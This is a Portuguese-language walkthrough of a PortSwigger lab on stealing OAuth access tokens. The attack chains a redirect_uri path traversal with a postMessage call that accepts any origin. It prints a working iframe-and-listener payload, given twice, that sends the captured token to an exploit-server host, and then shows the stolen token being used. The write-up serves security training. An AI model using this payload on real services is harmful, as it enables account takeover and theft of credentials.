# Lab 05 — Stealing OAuth Access Tokens via a Proxy Page

**Nível:** Expert
**URL:** https://portswigger.net/web-security/oauth/lab-oauth-stealing-oauth-access-tokens-via-a-proxy-page
**Categoria:** OAuth

## Objetivo
Explorar `postMessage()` com wildcard de origem para vazar o access token do administrador via uma página proxy e obter a API key.

## Vulnerabilidade
Duas vulnerabilidades encadeadas:
1. `redirect_uri` vulnerável a path traversal — permite redirecionar o fluxo OAuth para `/post/comment/comment-form`
2. A página `/post/comment/comment-form` usa `postMessage()` com origem wildcard (`*`) — qualquer janela pode receber a mensagem com os dados da página, incluindo o fragmento de URL com o access token

## Credenciais
- Conta própria: `wiener:peter`
- Admin: conta a ser atacada

## Passos para resolver
1. Confirmar path traversal no `redirect_uri`:
   ```
   redirect_uri=https://LAB-ID.web-security-academy.net/oauth-callback/../post/comment/comment-form
   ```
2. Auditar o JavaScript da página `comment-form` — confirmar `postMessage()` com `targetOrigin: '*'` (wildcard de origem)
3. Criar exploit no exploit server que usa iframe para iniciar OAuth e listener para capturar a mensagem:
   ```javascript
   <iframe src="https://oauth-SERVER/auth?client_id=CLIENT_ID&redirect_uri=https://LAB-ID/oauth-callback/../post/comment/comment-form&response_type=token&nonce=RANDOM&scope=openid profile email">
   </iframe>
   <script>
   window.addEventListener('message', function(e) {
     fetch("https://exploit-server.net/log?token=" + encodeURIComponent(e.data))
   }, false)
   </script>
   ```
4. Entregar ao admin — o iframe executa o fluxo OAuth com `redirect_uri` apontando para `comment-form`
5. A página `comment-form` recebe o token no fragmento e o envia via `postMessage` para a janela pai (o exploit server)
6. O listener captura o token e o registra no access log
7. Usar o token: `GET /me` com `Authorization: Bearer TOKEN`
8. Submeter a API key obtida

## Payload / Exploit
```javascript
// Exploit no servidor
<iframe src="https://oauth-SERVER/auth?client_id=CLIENT_ID&redirect_uri=https://LAB-ID/oauth-callback/../post/comment/comment-form&response_type=token&nonce=RANDOM&scope=openid profile email">
</iframe>
<script>
window.addEventListener('message', function(e) {
  fetch("https://exploit-server.net/log?token=" + encodeURIComponent(e.data))
}, false)
</script>
```

```http
# Uso do token capturado
GET /me HTTP/1.1
Authorization: Bearer STOLEN_TOKEN
```

## Por que funciona
O iframe carrega `comment-form` com o access token no fragmento de URL. O JavaScript de `comment-form` usa `postMessage()` para comunicar com a janela pai — mas com `targetOrigin: '*'`, qualquer origem pode receber a mensagem, incluindo o exploit server. O `window.addEventListener('message', ...)` no exploit server escuta e recebe o token. A comunicação cross-origin via `postMessage` sem restrição de origem é o canal de exfiltração, tornando o path traversal no `redirect_uri` a chave para redirecionar o fluxo OAuth para essa página proxy vulnerável.
